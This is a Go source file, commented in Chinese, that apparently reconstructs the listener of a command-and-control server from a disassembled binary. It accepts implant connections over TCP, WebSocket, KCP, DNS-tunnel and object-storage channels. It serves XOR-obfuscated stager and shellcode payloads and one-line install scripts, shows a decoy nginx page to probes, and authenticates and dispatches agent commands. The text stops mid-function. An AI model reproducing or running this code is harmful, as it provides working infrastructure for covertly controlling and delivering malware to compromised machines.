package server

import (
	"bufio"
	"crypto/aes"
	"crypto/cipher"
	"crypto/md5"
	"crypto/rand"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"strconv"
	"strings"
	"sync"
	"time"
)

// 本文件还原 Listener 的真实监听运行时（原程序 B5in4l3.StartListener / StopListener + 连接处理 0x16289e0 +
// 命令分发 0x162b5c0 + 会话循环 0x162d540）。
//
// 依据：静态/协议_握手与帧格式.md；静态/rea_server/core/{handle_full,b5c0,d540,c7e0}.txt。
// tcp/ws：真实 accept + 握手/命令协议；kcp/dns/doh/dot：按原版打开 UDP 套接字（协议层未还原）；
// oss：不占本地端口（原版 add 后无新 socket，走 OSS 轮询）。

const (
	agentProtoVersion = "4.9.3" // 握手第一帧原文（s_1b2962c）
	agentFrameMax     = 0x8000  // BufferreadRequest / GetShortLenContent 上限
	agentVkeyLen      = 32      // vkey 固定 32 字节
	agentHandshakeTO  = 10 * time.Second
)

type activeListener struct {
	ln   net.Listener
	pc   net.PacketConn
	kl   *kcpListener
	dns  *dnsTransport
	oss  *ossTransport
	done chan struct{}
}

func (a *activeListener) Close() {
	close(a.done)
	if a.ln != nil {
		_ = a.ln.Close()
	}
	if a.pc != nil {
		_ = a.pc.Close()
	}
	if a.dns != nil {
		_ = a.dns.Close()
	}
	if a.oss != nil {
		_ = a.oss.Close()
	}
	if a.kl != nil {
		_ = a.kl.Close()
	}
}

type listenerRTState struct {
	mu     sync.Mutex
	active map[int]*activeListener

	sessMu   sync.Mutex
	sessions map[int]net.Conn // clientID -> agent conn（收到 main 命令后登记）
}

var listenerRT = &listenerRTState{
	active:   map[int]*activeListener{},
	sessions: map[int]net.Conn{},
}

// StartListenerRuntime 打开监听端口并启动 accept 循环。
// 原版：B5in4l3.StartListener（0x1626260）按 Mode 分派；130 原版实测：
//   - tcp/ws（及其它未知值）：net.Listen("tcp", ListenAddr) + accept 循环（Pu52x7Ws/RcfSpm28o）
//   - kcp：kcp-go ListenWithOptions(ListenAddr, AES(md5hex(EncryptSalt)), 150, 3)（UDP + FEC + AES 块加密，
//     见 kcp_session.go）；accept 后按原版 IE0U6FJ 设会话参数再进 handleListenerConn。
//   - dns/doh/dot：net.ListenPacket("udp", ListenAddr)（协议层未还原，add 后 ss 多出 UNCONN UDP 套接字）
//   - oss：不占本地端口（add 成功但无新 socket）
//
// 绑定失败由调用方按原版文案包装成 "listener %d start error addr %s open failed"。
func StartListenerRuntime(l *Listener) error {
	a := &activeListener{done: make(chan struct{})}
	switch l.Mode {
	case "oss":
		// 原版 StartListener 的 oss 分支 → fDwEYT6.ZAPpbWbRt：无本地监听端口，
		// 通过 OssUrl 对象存储（<md5(key)>w.jpg / <md5(key)>r.jpg）收发 KCP 报文（明文 KCP + AES，无 FEC）。
		ot, err := newOSSTransport(l)
		if err != nil {
			return err
		}
		a.oss = ot
		a.kl = ot.kl
	case "kcp":
		// 原版 OjUITH14_B：md5Hex(EncryptSalt) → NewAESBlockCrypt → ListenWithOptions(addr, block, 150, 3)
		block, err := newKCPBlockCrypt([]byte(md5HexString(l.EncryptSalt)))
		if err != nil {
			return err
		}
		kl, err := newKCPListener(l.ListenAddr, block, kcpRemoteDiagShards, kcpRemoteParityShards)
		if err != nil {
			return err
		}
		a.kl = kl
	case "dns", "doh", "dot":
		// 原版 StartListener 对 dns/doh/dot 三种 Mode 走同一分支 Gtbv6RP9J.UPdcf_fhhzKX →
		// B7EtaOzW4AM.FWYv0HBmeQt（130 实测 doh/dot 监听器在同一 UDP 端口上也按 DNS 报文应答）：
		// DNS 隧道（UDP 套接字 + KCP over DNS）。
		dt, err := newDNSTransport(l)
		if err != nil {
			return err
		}
		a.dns = dt
		a.kl = dt.kl
	default:
		ln, err := net.Listen("tcp", l.ListenAddr)
		if err != nil {
			return err
		}
		a.ln = ln
	}
	listenerRT.mu.Lock()
	if _, exists := listenerRT.active[l.Id]; exists {
		listenerRT.mu.Unlock()
		a.Close()
		return errors.New("listener already active")
	}
	listenerRT.active[l.Id] = a
	listenerRT.mu.Unlock()
	if a.ln != nil {
		go a.acceptLoop(l)
	}
	if a.dns != nil {
		go a.dnsAcceptLoop(l)
	} else if a.oss != nil {
		go a.ossAcceptLoop(l)
	} else if a.kl != nil {
		go a.kcpAcceptLoop(l)
	}
	return nil
}

// kcpAcceptLoop 对应原版 NMcXVj：AcceptKCP 循环 → IE0U6FJ 会话参数 → 新协程 AddClient/handleConn。
func (a *activeListener) kcpAcceptLoop(l *Listener) {
	for {
		sess, err := a.kl.AcceptKCP()
		if err != nil {
			return
		}
		// 原版 Gtbv6RP9J.IE0U6FJ：
		sess.SetStreamMode(true)
		sess.SetWindowSize(0x400, 0x400)
		sess.SetNoDelay(1, 10, 2, 1)
		sess.SetACKNoDelay(true)
		sess.SetWriteDelay(false)
		go handleListenerConn(sess, l)
	}
}

// StopListenerRuntime 关闭监听端口与 accept 循环。
func StopListenerRuntime(id int) {
	listenerRT.mu.Lock()
	a, ok := listenerRT.active[id]
	if ok {
		delete(listenerRT.active, id)
	}
	listenerRT.mu.Unlock()
	if ok {
		a.Close()
	}
}

// ListenerRuntimeActive 报告某 id 的监听是否在运行。
func ListenerRuntimeActive(id int) bool {
	listenerRT.mu.Lock()
	defer listenerRT.mu.Unlock()
	_, ok := listenerRT.active[id]
	return ok
}

func (a *activeListener) acceptLoop(l *Listener) {
	for {
		conn, err := a.ln.Accept()
		if err != nil {
			select {
			case <-a.done:
				return
			default:
				// 临时错误（如 fd 用尽）继续，永久错误退出。
				if ne, ok := err.(net.Error); ok && ne.Temporary() {
					time.Sleep(50 * time.Millisecond)
					continue
				}
				return
			}
		}
		go handleListenerConn(conn, l)
	}
}

// ---- 协议帧：[4 字节小端长度][payload]（GetLen / SEki7QdDZp）----

func readProtoFrame(br *bufio.Reader) ([]byte, error) {
	var hdr [4]byte
	if _, err := io.ReadFull(br, hdr[:]); err != nil {
		return nil, err
	}
	n := int(binary.LittleEndian.Uint32(hdr[:]))
	if n < 0 || n > agentFrameMax {
		return nil, fmt.Errorf("frame too large: %d", n)
	}
	buf := make([]byte, n)
	if _, err := io.ReadFull(br, buf); err != nil {
		return nil, err
	}
	return buf, nil
}

func writeProtoFrame(w io.Writer, b []byte) error {
	var hdr [4]byte
	binary.LittleEndian.PutUint32(hdr[:], uint32(len(b)))
	if _, err := w.Write(hdr[:]); err != nil {
		return err
	}
	_, err := w.Write(b)
	return err
}

// ---- 连接入口（0x16289e0）----

func handleListenerConn(conn net.Conn, l *Listener) {
	defer conn.Close()
	// 原版 0x16289e0 开头先看 Mode（a2/a3）：
	//   "tcp"/"ws" → 继续走 HTTP/Peek 路由与 encrypted-stream（YvtEFUKBqKY 包装）；
	//   其它（kcp/dns/doh/dot/oss）→ 直接跳到 0x162a23b 的明文协议握手：不套 encrypted-stream，
	//   帧格式仍是 [4B LE 长度 + 内容]，版本/回包/vkey 均为原始明文字节（130 解密抓包确认）。
	switch l.Mode {
	case "kcp", "dns", "doh", "dot", "oss":
		conn = wrapConnRawLog(conn)
		handleListenerAgent(conn, bufio.NewReaderSize(conn, agentFrameMax), l)
		return
	}
	br := bufio.NewReaderSize(conn, agentFrameMax)
	head, err := br.Peek(6)
	if err != nil {
		return
	}
	// 原版 0x16289e0 入口按 Peek(6) 的 6 字节分类（不是按解析后的 URL）：
	//   "GET /?" → 下载/查询分支（0x1628f7f → ReadRequest → FormValue）
	//   "GET /s" → 脚本分支（0x162995e → ReadRequest → 比较 RequestURI 4 字节）
	//   其余 "GET /"（5 字节前缀）或恰为 "POST /" → WebSocket/诱饵分支（0x162a0b3 → 0x162a11b Upgrade）
	//   其它（PUT/HEAD/OPTIONS、stub 4 字节 tag、"4.9.3" 版本帧…）→ agent 加密流协议路径。
	// 6 字节直连 stager token（小体积 Stage 客户端 / 一键上线脚本拉取的 stage 载荷回连时发送）：
	// 原版 0x16289e0 对 Peek(6) 的 8 个 token 走各架构下载分支（sub_163a720 等），不是 agent 加密流。
	if platform, ok := directLoaderPlatforms[string(head)]; ok {
		handleListenerDirectLoader(conn, br, l, platform)
		return
	}
	isGet := string(head[:4]) == "GET "
	switch {
	case isGet && string(head[4:6]) == "/?":
		handleListenerQuery(conn, br, l)
		return
	case isGet && string(head[4:6]) == "/s":
		handleListenerScript(conn, br, l)
		return
	case (isGet && string(head[:5]) == "GET /") || string(head) == "POST /":
		handleListenerFallback(conn, br, l)
		return
	}
	// 其余 token（a32/a64/d64/w32/w64/l32/l64/m64 + 3 空格）以及非 HTTP 请求：
	// agent 连接自此进入 encrypted-stream（AES-256-GCM，key=MD5-hex(EncryptSalt)，服务端 Initiator=false）。
	enc, err := newEncConn(conn, br, l.EncryptSalt, false)
	if err != nil {
		log.Printf("listener %d: init encrypted stream: %v", l.Id, err)
		return
	}
	handleListenerAgent(enc, bufio.NewReaderSize(enc, agentFrameMax), l)
}

// directLoaderPlatforms 是直连 stager 的 6 字节 token → 平台文件名（8 个 token 各带 3 个空格）。
var directLoaderPlatforms = map[string]string{
	"a32   ": "linux_arm",
	"a64   ": "linux_arm64",
	"d64   ": "darwin_amd64",
	"w32   ": "windows_i386.exe",
	"w64   ": "windows_amd64.exe",
	"l32   ": "linux_i386",
	"l64   ": "linux_amd64",
	"m64   ": "darwin_arm64",
}

// handleListenerDirectLoader 还原直连 stager 回连取载荷（130 oracle 实测）：
//   - stager 连接后发 6B token + 2B 大端端口 + 32B host（NUL 右填充）；
//   - 服务端按 token 选平台、按监听器 Mode 选模板：windows → shellcode/{Mode}_{platform}，
//     其余 → stageless/{Mode}_{platform}；配置块 server=host:port（ws 加 ws://）、type=Mode、
//     vkey=Listener.Vkey、salt=Listener.EncryptSalt、proxy=""、l=false、e=false、d=30、h=10；
//   - 整包逐字节 XOR 0x99 后裸写（无 HTTP 响应头）并关闭；stager XOR 还原写入 memfd 后 fexecve。
//   - d/h 与 GET /? 分支一样固定 30/10（130 用自定义 55/12 的临时监听器实测仍是 30/10）。
func handleListenerDirectLoader(conn net.Conn, br *bufio.Reader, l *Listener, platform string) {
	_ = conn.SetReadDeadline(time.Now().Add(15 * time.Second))
	var req [40]byte
	if _, err := io.ReadFull(br, req[:]); err != nil {
		return
	}
	port := int(binary.BigEndian.Uint16(req[6:8]))
	host := strings.TrimRight(string(req[8:40]), "\x00")
	t := l.Mode
	tmplName := "stageless/" + t + "_" + platform
	if strings.HasPrefix(platform, "windows") {
		tmplName = "shellcode/" + t + "_" + platform
	}
	tmpl, err := assetRead(tmplName)
	if err != nil {
		return
	}
	// 130 实测：直连 stager 分支即使 ws 监听，配置里 server 也是裸 host:port（不像 GET /? 分支加 ws://）。
	server := host + ":" + strconv.Itoa(port)
	body, err := fillConfigRegion(tmpl, payloadConfig{
		Server: server,
		Type:   t,
		Vkey:   l.Vkey,
		Proxy:  "",
		Salt:   l.EncryptSalt,
		L:      false,
		E:      false,
		D:      30,
		H:      10,
	})
	if err != nil {
		return
	}
	for i := range body {
		body[i] ^= 0x99
	}
	_, _ = conn.Write(body)
}

// handleListenerScript 复刻脚本分支（0x162995e → 0x1629a99）：GET /slt /slw /slk /swt /sww /swk。
// 原版用 RequestURI 与 4 字节常量精确比较（带 query 即失配 → 静默断开），Host 头按第一个 ':' 拆 host/port，
// 无 ':' 时 port 默认 "80"；模板取 script/linux.sh 或 script/windows.bat，替换见下；kcp 额外把
// "stage=true" 换成 "stage=false&encode=false"（130 实测 /slk、/swk）。
func handleListenerScript(conn net.Conn, br *bufio.Reader, l *Listener) {
	_ = conn.SetReadDeadline(time.Now().Add(15 * time.Second))
	req, err := http.ReadRequest(br)
	if err != nil {
		return
	}
	var scriptName, mode string
	switch req.RequestURI {
	case "/slt":
		scriptName, mode = "linux.sh", "tcp"
	case "/slw":
		scriptName, mode = "linux.sh", "ws"
	case "/slk":
		scriptName, mode = "linux.sh", "kcp"
	case "/swt":
		scriptName, mode = "windows.bat", "tcp"
	case "/sww":
		scriptName, mode = "windows.bat", "ws"
	case "/swk":
		scriptName, mode = "windows.bat", "kcp"
	}
	if scriptName == "" {
		return
	}
	host, port := req.Host, "80"
	if i := strings.Index(host, ":"); i >= 0 {
		host, port = host[:i], host[i+1:]
	}
	tmpl, err := assetRead("script/" + scriptName)
	if err != nil {
		return
	}
	body := string(tmpl)
	body = strings.ReplaceAll(body, "host.com:55555", host+":"+port)
	body = strings.ReplaceAll(body, "h=host.com", "h="+host)
	body = strings.ReplaceAll(body, "p=55555", "p="+port)
	body = strings.ReplaceAll(body, "t=tp", "t="+mode)
	if mode == "kcp" {
		body = strings.ReplaceAll(body, "stage=true", "stage=false&encode=false")
	}
	body = strings.ReplaceAll(body, "agent", "f5bd816f"+mode)
	writeListenerDownload(conn, scriptName, []byte(body))
}

// handleListenerFallback 复刻 0x162a0b3 → 0x162a11b 的 WebSocket 握手 / 探针诱饵分支
// （130 逐项实测）：
//   - "POST /…" 或 Method!=GET → 诱饵；
//   - Sec-WebSocket-Key 存在但长度 != 24（原版只校验字符串长度，不做 base64 解码）→ 诱饵；
//   - Sec-WebSocket-Version 头不存在 → 诱饵；存在但不等于 "13"（去首尾空白后，如 "13, 8"/"8"/空）→ 426；
//   - Version=="13" 但 Key 缺失 → 诱饵；
//   - 否则（不校验 Connection/Upgrade 头）→ 101 + Sec-WebSocket-Accept=base64(sha1(key+GUID))，
//     随后同一 TCP 连接直接走 encrypted-stream agent 协议（不做 WebSocket 帧封装）。
//   - 诱饵 = 固定 717 字节 nginx 欢迎页响应（listenerDecoyNginxResp），写完关闭连接。
func handleListenerFallback(conn net.Conn, br *bufio.Reader, l *Listener) {
	_ = conn.SetReadDeadline(time.Now().Add(15 * time.Second))
	req, err := http.ReadRequest(br)
	if err != nil {
		return
	}
	if req.Method != "GET" || !req.ProtoAtLeast(1, 1) {
		_, _ = conn.Write([]byte(listenerDecoyNginxResp))
		return
	}
	keyVals := req.Header["Sec-Websocket-Key"]
	if len(keyVals) > 0 && len(keyVals[0]) != 24 {
		_, _ = conn.Write([]byte(listenerDecoyNginxResp))
		return
	}
	verVals := req.Header["Sec-Websocket-Version"]
	if len(verVals) == 0 {
		_, _ = conn.Write([]byte(listenerDecoyNginxResp))
		return
	}
	if verVals[0] != "13" {
		_, _ = conn.Write([]byte(listenerWSVersionErrResp))
		return
	}
	if len(keyVals) == 0 || keyVals[0] == "" {
		_, _ = conn.Write([]byte(listenerDecoyNginxResp))
		return
	}
	resp := "HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: " + wsAcceptKey(keyVals[0]) + "\r\n\r\n"
	if _, err := conn.Write([]byte(resp)); err != nil {
		return
	}
	enc, err := newEncConn(conn, br, l.EncryptSalt, false)
	if err != nil {
		log.Printf("listener %d: ws init encrypted stream: %v", l.Id, err)
		return
	}
	handleListenerAgent(enc, bufio.NewReaderSize(enc, agentFrameMax), l)
}

// handleListenerQuery 复刻连接处理主函数 0x16289e0 的 `GET /?a&h&t&p&encode&stage` 下载分支
// （130 多组参数实测，见 README §45）：
//   - a: 8 种平台码 → 平台名（w64/w32/l64/l32/a64/a32/d64/m64）；
//   - t: tcp/ws（stage 与 windows 非 stage 仅这两种模板存在；linux/darwin 非 stage 另支持 kcp/dns/oss）；
//   - h/p: 拼 host:port；h>32 或 p 非数字 → 静默断开；
//   - stage=="true" → 模板 stage/{t}_{platform}，按 Stage 规则填 host/port；
//     否则 → windows 用 shellcode/{t}_{platform}，其余用 stageless/{t}_{platform}，
//     填 20480B 配置块（server=h:p,type=t,vkey=Listener.Vkey,proxy="",salt=EncryptSalt,l=false,e=false,d=30,h=10）；
//   - encode!="false"（默认）→ 整包每字节 XOR 0x99（stage 分支不受 encode 影响）；
//   - key 非空走加密 JSON 配置分支：hex(key) → AES-256-CBC(md5hex(Vkey)) → PKCS#7 去填充 → conf JSON
//     → 按 conf 的 arch/tp/host/port/encode/xor_byte 构建非 stage 载荷（见 handleListenerKeyDownload）。
//   - 响应头：Access-Control-Allow-Origin: * / Content-Type: application/x-download;charset=utf-8 /
//     Content-Disposition:attachment; filename=<platform> / Content-Length。
//   - 该分支不处理 WebSocket 升级（带 Upgrade 头也走普通表单解析，130 实测 /?a=… 仍返回载荷）。
func handleListenerQuery(conn net.Conn, br *bufio.Reader, l *Listener) {
	_ = conn.SetReadDeadline(time.Now().Add(15 * time.Second))
	req, err := http.ReadRequest(br)
	if err != nil {
		return
	}

	_ = req.ParseForm()
	q := req.URL.Query()
	fv := func(k string) string {
		if v := q.Get(k); v != "" {
			return v
		}
		return req.FormValue(k)
	}
	a, h, t, p := fv("a"), fv("h"), fv("t"), fv("p")
	// 130 oracle 实测：t 末尾的下划线被忽略（t=ws_ / t=ws__ / t=tcp__ 与 ws/tcp 响应逐字节相同；
	// t=ws_x / wsx / WS 均静默断开）。HTTP 型 stager（stage/ws_* 模板硬编码 "ws_"）依赖该规则。
	t = strings.TrimRight(t, "_")
	key, encode, stage := fv("key"), fv("encode"), fv("stage")
	if key != "" {
		handleListenerKeyDownload(conn, l, key)
		return
	}
	if a == "" || h == "" || t == "" || p == "" {
		log.Printf("listener %d: %s download request form error from %s", l.Id, req.URL.Path, conn.RemoteAddr())
		return
	}
	platform := map[string]string{
		"w64": "windows_amd64.exe", "w32": "windows_i386.exe",
		"l64": "linux_amd64", "l32": "linux_i386",
		"a64": "linux_arm64", "a32": "linux_arm",
		"d64": "darwin_amd64", "m64": "darwin_arm64",
	}[a]
	if platform == "" {
		return
	}
	port, err := strconv.Atoi(p)
	if err != nil || port < 0 || port > 65535 {
		return
	}
	var body []byte
	if stage == "true" {
		tmpl, err := assetRead("stage/" + t + "_" + platform)
		if err != nil {
			return
		}
		body, err = fillStageTemplate(tmpl, h, port)
		if err != nil {
			return
		}
	} else {
		var tmplName string
		if strings.HasPrefix(platform, "windows") {
			tmplName = "shellcode/" + t + "_" + platform
		} else {
			tmplName = "stageless/" + t + "_" + platform
		}
		tmpl, err := assetRead(tmplName)
		if err != nil {
			return
		}
		server := h + ":" + strconv.Itoa(port)
		if t == "ws" {
			server = "ws://" + server // 130 实测：ws 的 server 带 ws:// 前缀（kcp/dns/oss 不带）
		}
		cfg := payloadConfig{
			Server: server,
			Type:   t,
			Vkey:   l.Vkey,
			Proxy:  "",
			Salt:   l.EncryptSalt,
			L:      false,
			E:      false,
			D:      30,
			H:      10,
		}
		body, err = fillConfigRegion(tmpl, cfg)
		if err != nil {
			return
		}
		if encode != "false" {
			for i := range body {
				body[i] ^= 0x99
			}
		}
	}
	writeListenerDownload(conn, platform, body)
}

// writeListenerDownload 写监听器 HTTP 下载响应（原版固定头顺序，130 抓包确认）。
func writeListenerDownload(conn net.Conn, filename string, body []byte) {
	writeListenerDownloadHeader(conn, filename, len(body))
	_, _ = conn.Write(body)
}

// writeListenerDownloadHeader 只写下载响应头（Content-Length 用未 XOR 的原始长度）。
func writeListenerDownloadHeader(conn net.Conn, filename string, n int) {
	hdr := fmt.Sprintf("HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nContent-Type: application/x-download;charset=utf-8\r\nContent-Disposition:attachment; filename=%s\r\nContent-Length: %d\r\n\r\n", filename, n)
	_, _ = conn.Write([]byte(hdr))
}

// stageKeyConf 是 GET /?key= 分支解密出的 JSON（原版 HC3m77z0DNg.conf，字段 tag 见静态/structs.txt）。
type stageKeyConf struct {
	Arch    string `json:"arch"`
	Tp      string `json:"tp"`
	Host    string `json:"host"`
	Port    string `json:"port"`
	Proxy   string `json:"proxy"`
	Encode  bool   `json:"encode"`
	XORByte string `json:"xor_byte"`
}

// handleListenerKeyDownload 复刻连接处理 0x16296ec–0x16298e5 的 `GET /?key=` 分支（130 gdb 实测 + 反汇编）：
//  1. key 十六进制解码（原地 hex.Decode；非法/奇数长度 → 静默断开）；
//  2. AES-256-CBC 解密：key=md5hex(Listener.Vkey) 的 32B ASCII，iv=同串前 16B ASCII（cipher.NewCBCDecrypter；
//     len%16!=0 → 静默断开）；
//  3. PKCS#7 去填充（末字节 pad，取 data[:len-pad]；pad>len → 静默断开；不校验填充内容）；
//  4. json.Unmarshal 到 stageKeyConf（失败静默断开；不认识的字段忽略）；
//  5. 用该 conf 构建“非 stage”载荷，与普通下载分支共用 MFMQjp 逻辑：
//     - arch 已是平台名（linux_amd64 / windows_amd64.exe …，不经过 a=w64 的映射）；
//     windows* → shellcode/%s_%s，其余 → stageless/%s_%s（模板不存在 → 静默断开，未写任何响应）；
//     - server=host+":"+port（tp=="ws" 时加 ws:// 前缀）；vkey/salt 用 Listener 自己的；
//     proxy 字段被忽略（130 实测 proxy="hello" 与空完全相同）；d=30,h=10,l=e=false；
//     - encode=true 时整包逐字节 XOR xor_byte[0]（130 实测 "AB" 只用 'A'；多字节只有首字节生效）；
//     响应头 Content-Length 用 XOR 前长度。
//     - 原版在 encode=true 且 xor_byte=="" 时已写完响应头后于 XOR 处 index panic（进程崩溃 exit status 2）；
//     重建版保持进程存活：同样只发响应头后断开连接（已在 README 记为有意差异）。
func handleListenerKeyDownload(conn net.Conn, l *Listener, key string) {
	raw, err := hex.DecodeString(key)
	if err != nil {
		return
	}
	if len(raw)%aes.BlockSize != 0 {
		return
	}
	md5hex := md5HexString(l.Vkey)
	blk, err := aes.NewCipher([]byte(md5hex))
	if err != nil {
		return
	}
	pt := make([]byte, len(raw))
	cipher.NewCBCDecrypter(blk, []byte(md5hex)[:aes.BlockSize]).CryptBlocks(pt, raw)
	if len(pt) == 0 {
		return
	}
	pad := int(pt[len(pt)-1])
	if pad > len(pt) {
		return
	}
	pt = pt[:len(pt)-pad]
	var conf stageKeyConf
	if err := json.Unmarshal(pt, &conf); err != nil {
		return
	}
	platform, t := conf.Arch, conf.Tp
	var tmplName string
	if strings.HasPrefix(platform, "windows") {
		tmplName = "shellcode/" + t + "_" + platform
	} else {
		tmplName = "stageless/" + t + "_" + platform
	}
	tmpl, err := assetRead(tmplName)
	if err != nil {
		return
	}
	server := conf.Host + ":" + conf.Port
	if t == "ws" {
		server = "ws://" + server
	}
	body, err := fillConfigRegion(tmpl, payloadConfig{
		Server: server,
		Type:   t,
		Vkey:   l.Vkey,
		Proxy:  "",
		Salt:   l.EncryptSalt,
		L:      false,
		E:      false,
		D:      30,
		H:      10,
	})
	if err != nil {
		return
	}
	if conf.Encode {
		if conf.XORByte == "" {
			// 原版此处 panic；重建版写完头后断开（不崩溃）。
			writeListenerDownloadHeader(conn, platform, len(body))
			log.Printf("listener %d: key download encode=true with empty xor_byte (original panics here)", l.Id)
			return
		}
		xb := conf.XORByte[0]
		for i := range body {
			body[i] ^= xb
		}
	}
	writeListenerDownload(conn, platform, body)
}

// handleListenerAgent 实现握手：版本帧 "4.9.3" → 第二帧 → 回 MD5("4.9.3") 的 JSON 字符串
// → 10s 内读 32 字节 vkey → "limi"/"vkey"/"sucs" → 读 4 字节命令。
func handleListenerAgent(conn net.Conn, br *bufio.Reader, l *Listener) {
	ver, err := readProtoFrame(br)
	if err != nil {
		return
	}
	if string(ver) != agentProtoVersion {
		log.Printf("listener %d: bad version frame %q from %s", l.Id, trimLog(ver, 24), conn.RemoteAddr())
		return
	}
	payload, err := readProtoFrame(br)
	if err != nil {
		return
	}

	// 原版：FKIK_V3bDAX.OALJw12472(s_1b2962c,5) = MD5("4.9.3") 的 32 字节 hex 原文
	// （130 实测加密流内明文为 32 字节 "a89a6dc5..."，无 JSON 引号）。
	sum := md5.Sum([]byte(agentProtoVersion))
	resp := []byte(hex.EncodeToString(sum[:]))
	if _, err := conn.Write(resp); err != nil {
		return
	}

	_ = conn.SetReadDeadline(time.Now().Add(agentHandshakeTO))
	key := make([]byte, agentVkeyLen)
	if _, err := io.ReadFull(br, key); err != nil {
		return
	}
	_ = conn.SetReadDeadline(time.Time{})
	vkey := string(key)

	appStore.mu.RLock()
	count := len(appStore.Clients)
	appStore.mu.RUnlock()
	if lim := appCfg.ClientLimit; lim > 0 && count >= lim {
		log.Printf("listener %d: License limit %d client", l.Id, lim)
		_, _ = conn.Write([]byte("limi"))
		return
	}

	client := findClientByVkey(vkey)
	if client == nil {
		// 未注册 agent 首连：vkey = MD5-hex(Listener.Vkey)（130 真 agent 抓包确认：新 agent 先以监听器
		// Vkey 认证 → conf 注册自己 → 换新 VerifyKey 再用 main/chan）。用伪客户端（Id=0, NoDisplay=true）
		// 只允许走 conf 分支（main/chan/file 对 Id=0 直接断开）。
		if md5HexString(l.Vkey) == vkey {
			client = &Client{NoDisplay: true}
		} else {
			_, _ = conn.Write([]byte("vkey"))
			return
		}
	}
	if _, err := conn.Write([]byte("sucs")); err != nil {
		return
	}
	cmd := make([]byte, 4)
	if _, err := io.ReadFull(br, cmd); err != nil {
		return
	}
	dispatchAgentCommand(conn, br, l, client, string(cmd), payload)
}

func trimLog(b []byte, n int) string {
	if len(b) > n {
		return string(b[:n]) + "…"
	}
	return string(b)
}

// findClientByVkey 复刻 GetIdByVerifyKey：客户端送来的 32 字节是 MD5-hex(Client.VerifyKey)
// （不是 VerifyKey 原文），且要求 Client.Status==true（130 反汇编 0x10e9620 实测）。
func findClientByVkey(vkey string) *Client {
	appStore.mu.RLock()
	defer appStore.mu.RUnlock()
	for _, c := range appStore.Clients {
		if c != nil && c.Status && md5HexString(c.VerifyKey) == vkey {
			return c
		}
	}
	return nil
}

// ---- 命令分发（0x162b5c0）----

func dispatchAgentCommand(conn net.Conn, br *bufio.Reader, l *Listener, client *Client, cmd string, payload []byte) {
	switch cmd {
	case "main":
		// 原版 b5c0 main 分支：client.NoDisplay==true 直接关闭连接；伪客户端（Id=0）同样不允许。
		if client.NoDisplay || client.Id == 0 {
			_ = conn.Close()
			return
		}
		handleAgentMain(conn, br, l, client)
	case "conf":
		// 原版 b5c0 conf 分支：要求 client.NoDisplay==true（隐藏客户端），否则直接关闭；
		// 通过后先 WriteAddOk 一字节（130 实测 0x01），再进入 conf 会话循环。
		if !client.NoDisplay {
			_ = conn.Close()
			return
		}
		if _, err := conn.Write([]byte{1}); err != nil {
			return
		}
		handleAgentConfSession(conn, br, l, client)
	case "rgst":
		// 0x162c7e0：读 4 字节 int32（小时）→ 以 RemoteAddr 的 IP 为 key 写入 FQOzUyw10w 表，
		// 值为 now + hours*time.Hour（ip_limit 启用时 SendLinkInfo 校验）。
		var hours int32
		if err := binary.Read(br, binary.LittleEndian, &hours); err != nil {
			return
		}
		ip := conn.RemoteAddr().String()
		if i := strings.Index(ip, ":"); i > 0 {
			ip = ip[:i]
		}
		ipLimitMap.Store(ip, time.Now().Add(time.Duration(hours)*time.Hour))
		log.Printf("listener %d: client %d rgst hours=%d ip=%s", l.Id, client.Id, hours, ip)
		// 原版 rgst 闭包执行完返回后连接不主动关闭（130 实测：0.8s 后 recv 仍为超时而非 EOF）。
		waitConnClose(br)
	case "sert":
		// 0x162b5c0 sert 分支：读 32 字节 md5hex(password) → task 匹配 → DealClient 转发。
		handleAgentSert(conn, br, l, client)
		return
	case "chan":
		// 0x162b5c0 chan 分支：mrQbkP mux 会话（Server 侧），登记到全局表（key=clientID），
		// 同时更新会话值：chanMux 与 conn（原版 chan 覆盖 conn 字段）。
		runClientMux(conn, br, client, l, "chan")
		return
	case "file":
		// 0x162b5c0 file 分支：另一条 mux 会话，登记为会话的 fileMux（不改 conn）。
		runClientMux(conn, br, client, l, "file")
		return
	case "p2pm":
		// 0x162b5c0 p2pm 分支：读 32 字节 md5hex(password) → task/会话匹配 → 下发 udpc + 地址。
		handleAgentP2PM(conn, br, l, client)
		return
	default:
		log.Printf("listener %d: client %d unknown command %q (payload %d B)", l.Id, client.Id, cmd, len(payload))
	}
}

// handleAgentMain 处理 main 命令：登记会话 → 标记 Client.IsConnect → 读健康帧保活。
// 原版 B5in4l3.GetHealthFromClient（0x1627300）处理健康帧，细节未还原。
func handleAgentMain(conn net.Conn, br *bufio.Reader, l *Listener, client *Client) {
	agentSessionSetConn(client.Id, conn)
	listenerRT.sessMu.Lock()
	if prev, ok := listenerRT.sessions[client.Id]; ok && prev != conn {
		_ = prev.Close() // 重复连接 WriteClose
	}
	listenerRT.sessions[client.Id] = conn
	listenerRT.sessMu.Unlock()

	appStore.mu.Lock()
	client.IsConnect = true
	client.Status = true
	_ = appStore.saveClientRowLocked(client)
	appStore.mu.Unlock()
	log.Printf("listener %d: client %d connected from %s\nIP: %s", l.Id, client.Id, client.Addr, conn.RemoteAddr())

	defer func() {
		listenerRT.sessMu.Lock()
		if listenerRT.sessions[client.Id] == conn {
			delete(listenerRT.sessions, client.Id)
		}
		listenerRT.sessMu.Unlock()
		appStore.mu.Lock()
		client.IsConnect = false
		_ = appStore.saveClientRowLocked(client)
		appStore.mu.Unlock()
		log.Printf("listener %d: client %d disconnected", l.Id, client.Id)
	}()

	for {
		if _, err := readProtoFrame(br); err != nil {
			return
		}
	}
}

// handleAgentConfSession 对应 0x162d540 会话循环（conf 命令之后）：
// 读 4 字节命令 + 帧（JSON）→ 注册 Client/Host/Task。
// 回执：WriteAddOk/WriteAddFail 的原文在 bss（初始化后才有值），这里按 1 字节 0x01/0x00 实现（推断，见 README）。
func handleAgentConfSession(conn net.Conn, br *bufio.Reader, l *Listener, client *Client) {
	ack := func(ok bool) {
		if ok {
			_, _ = conn.Write([]byte{1})
		} else {
			_, _ = conn.Write([]byte{0})
		}
	}
	for {
		cmd := make([]byte, 4)
		if _, err := io.ReadFull(br, cmd); err != nil {
			return
		}
		switch string(cmd) {
		case "conf":
			agentConfRegister(conn, br, l, client)
		case "host":
			raw, err := readProtoFrame(br)
			if err != nil {
				return
			}
			var h Host
			if err := json.Unmarshal(raw, &h); err != nil {
				ack(false)
				return
			}
			appStore.mu.Lock()
